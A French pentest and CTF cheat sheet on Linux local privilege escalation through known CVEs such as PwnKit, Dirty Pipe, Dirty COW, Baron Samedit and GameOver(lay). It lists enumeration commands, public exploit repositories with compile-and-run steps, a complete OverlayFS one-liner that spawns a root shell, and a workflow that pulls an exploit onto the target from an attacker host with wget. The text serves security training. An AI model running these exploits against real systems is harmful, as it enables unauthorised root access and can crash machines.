# Kernel / Local CVE Exploits — Linux PrivEsc

> Dernier recours, pas premier réflexe. Un exploit kernel/CVE local peut donner root, mais peut aussi **crash la machine**. En CTF ça passe; en pentest réel, il faut valider le risque.

## 1. Quand utiliser ce vecteur

Utilise-le quand :
- `sudo -l` ne donne rien d'exploitable
- pas de SUID/capabilities/cron/writable creds utiles
- le kernel ou un composant local (sudo, polkit/pkexec, glibc, overlayfs) est clairement vulnérable
- tu as confirmé la version exacte

N'utilise pas ça si une misconfig simple existe.

## 2. Énumération

```bash
uname -a
cat /proc/version
cat /etc/os-release
lsb_release -a 2>/dev/null
arch
dpkg -l | grep -E "sudo|polkit|pkexec" 2>/dev/null
rpm -qa | grep -E "sudo|polkit|pkexec" 2>/dev/null
sudo -V 2>/dev/null | head -2
getconf LONG_BIT
which gcc cc python3 perl wget curl 2>/dev/null
```

Questions clés :
- Kernel version exacte ?
- Distro + version (Ubuntu 18.04/20.04, Debian, CentOS...) ?
- Archi (`x86_64`, `i686`, `aarch64`) ?
- Peut-on compiler sur la cible ? Sinon cross-compile/compile sur VM identique.
- Protections (seccomp, AppArmor, SELinux, conteneur) ?

## 3. Schéma

```
Enum versions (kernel/sudo/polkit)
        │
        ▼
Identifier un candidat CVE PRÉCIS
(searchsploit, exploit-db, advisories, linux-exploit-suggester)
        │
        ▼
Vérifier prérequis (version, config, droits, binaire présent)
        │
        ▼
Choisir PoC fiable (source lisible, adapté à la distro)
        │
        ▼
Transférer / compiler / exécuter
        │
   ┌────┴────┐
   ▼         ▼
 root      crash / instable / no effect
             -> revenir à l'énum
```

## 4. Outils d'aide (à vérifier manuellement)

```bash
# Suggesteurs (peuvent donner des faux positifs)
./linux-exploit-suggester.sh
./linux-exploit-suggester-2.pl
# linpeas signale aussi des CVE candidates

# searchsploit (local exploit-db)
searchsploit "linux kernel ubuntu 16.04 privilege escalation"
searchsploit "polkit pkexec"
searchsploit -m linux/local/40839.c
```

> Ne jamais lancer un exploit juste parce qu'un suggesteur l'affiche. Lire la CVE, la version affectée, et le PoC.

## 5. CVE / exploits locaux majeurs (réels)

### 5.1 PwnKit — CVE-2021-4034 (Polkit `pkexec`)
- **Type** : local privilege escalation (pas kernel).
- **Composant** : `pkexec` (SUID root) présent sur presque toutes les distros Linux depuis longtemps.
- **Impact** : utilisateur local non privilégié -> root.
- **Très fréquent** : HTB/THM/PG/OffSec labs, machines non patchées.

Détection :
```bash
ls -la /usr/bin/pkexec
which pkexec
# vuln si pkexec présent et système non patché (jan 2022+ patch selon distro)
```

PoC (référence publique) :
```bash
# Exemple avec PoC C (berdav / arthepsy)
git clone https://github.com/berdav/CVE-2021-4034.git
cd CVE-2021-4034
make
./cve-2021-4034
# id
# uid=0(root) ...
```

Autres variantes PoC : python, bash (selon env). Référence : Qualys advisory.

### 5.2 Dirty Pipe — CVE-2022-0847
- **Type** : kernel.
- **Versions** : Linux 5.8+ vulnérables jusqu'aux correctifs (5.16.11, 5.15.25, 5.10.102 fixés; selon branches).
- **Impact** : écriture dans des fichiers read-only (arbitrary file overwrite) via pipe. Peut mener à root en modifiant `/etc/passwd` ou un binaire SUID.

Détection :
```bash
uname -r
# ex: 5.13.0-37-generic -> candidat
```

Exploitation (principe) :
```bash
# Compiler le PoC sur une machine compatible
gcc exploit.c -o exploit -static
./exploit
```

PoC de référence : https://github.com/Arinerron/CVE-2022-0847 (et dérivés).  
Usage classique : overwrite `/etc/passwd` pour injecter une entrée root, ou hijack SUID.

### 5.3 Dirty COW — CVE-2016-5195
- **Type** : kernel race condition (copy-on-write).
- **Versions** : vieux kernels (avant patch 2016, ~2.6.22 à 4.8).
- **Impact** : écriture sur mapping read-only.
- **Contexte** : legacy, mais encore vu en labs/anciennes boxes.

Détection :
```bash
uname -r
# ex: 3.13.0 / 4.4.0 ancien non patché
```

Exemple (variante `dirty.c` / firefart) :
```bash
searchsploit dirtycow
# Exemple classique: 40839.c (pokemon/firefart variant selon PoC)
gcc -pthread dirty.c -o dirty -lcrypt
./dirty
# crée/modifie un user root selon PoC
su firefart
```

Référence : https://dirtycow.ninja/

### 5.4 Baron Samedit — CVE-2021-3156 (sudo)
- **Type** : heap-based buffer overflow dans sudo (pas kernel).
- **Versions** : sudo 1.8.2–1.8.31p2, 1.9.0–1.9.5p1.
- **Détection** :
```bash
sudo -V | head -1
sudoedit -s '\'   # test (selon version) : crash/erreur suspecte
```
- **PoC** : https://github.com/blasty/CVE-2021-3156 (cibles spécifiques).

### 5.5 GameOver(lay) — CVE-2023-2640 / CVE-2023-32629 (Ubuntu OverlayFS)
- **Type** : local privesc Ubuntu via OverlayFS.
- **Cible** : certaines versions Ubuntu (ex: 20.04/22.04 selon patch level).
- **Intérêt** : vu en labs modernes.

Détection/exploit (principe, PoC public) :
```bash
unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p*3 l/;
setcap cap_setuid+eip l/python3;mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*;" && u/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
> Commande à valider selon l'environnement exact; ne pas lancer aveuglément.

### 5.6 Polkit pkexec / dbus — CVE-2021-3560
- **Type** : auth bypass polkit (timing).
- **Cible** : polkit versions vulnérables (RHEL/CentOS/Fedora/Ubuntu selon époque).
- **Usage** : créer un user admin via dbus messages timing.

Plus délicat/timing-dépendant; PoC publics existent.

### 5.7 Netfilter / nftables (ex: CVE-2022-25636, CVE-2023-32233)
- **Type** : kernel, exploitation plus avancée.
- **Contexte** : réaliste en recherche/CTF avancé, moins "plug and play".
- **Risque** : crash élevé.

### 5.8 Autres à connaître
- **CVE-2017-16995** (eBPF verifier) — vieux kernels.
- **CVE-2021-3493** (OverlayFS Ubuntu) — très commun sur Ubuntu 20.04 non patché.
- **CVE-2022-2586** (nft_object) — selon versions.
- **Sudo** CVE plus récents selon versions.

## 6. Exemple pratique (workflow réel)

```bash
# 1. Enum
uname -a
# Linux target 5.13.0-37-generic #42~20.04.1-Ubuntu SMP x86_64 GNU/Linux
cat /etc/os-release
# Ubuntu 20.04.x

# 2. Hypothèse: Dirty Pipe possible (5.13 vulnérable)
searchsploit dirty pipe
# ou vérification manuelle de la branche kernel

# 3. Préparer PoC sur machine attaquante (même arch)
# Télécharger source PoC connue
# Vérifier le code rapidement (pas de binaire opaque inconnu)

# 4. Transfert
python3 -m http.server 8000
# cible:
wget http://ATTACKER:8000/exp -O /tmp/exp
chmod +x /tmp/exp

# 5. Exécution
/tmp/exp
id
```

## 7. Compilation & transfert (notes opérateur)

```bash
# Compiler statique si possible (évite soucis glibc)
gcc exploit.c -o exploit -static

# Si pas de gcc sur cible
# compiler sur VM même distro/arch, puis transférer

# Cross-compile 32-bit (si nécessaire)
gcc -m32 exploit.c -o exploit32

# Vérifier binaire
file exploit
ldd exploit
```

Si `gcc` absent mais `cc`/`clang` présent, adapter. Sinon transfert binaire.

## 8. Risques & bonnes pratiques

- **Snapshot / sauvegarde mentale** : en lab, tu peux casser; en prod, non.
- **Lire le PoC** : certains "PoC" publics sont malveillants.
- **Un exploit = une cible précise** : mauvaise version = crash probable.
- **Nettoyer** : supprimer binaires dans `/tmp`, `/dev/shm`.
- **Préférer les privesc userspace fiables** : PwnKit/CVE sudo souvent plus stables que kernel brut, mais toujours valider.

## 9. Checklist

```text
[ ] uname -a / os-release / arch
[ ] Versions sudo/pkexec/polkit
[ ] Candidat CVE précis identifié
[ ] Prérequis vérifiés (version/config)
[ ] PoC lu / source fiable
[ ] Compilation adaptée (arch/glibc/static)
[ ] Backup/risque évalué
[ ] Payload exécuté + preuve (id)
[ ] Nettoyage artefacts
```

## Références
- https://www.exploit-db.com/
- https://github.com/The-Z-Labs/linux-exploit-suggester
- https://github.com/jondonas/linux-exploit-suggester-2
- https://github.com/peass-ng/PEASS-ng
- https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
- https://dirtypipe.cm4all.com/
- https://dirtycow.ninja/
- https://github.com/blasty/CVE-2021-3156
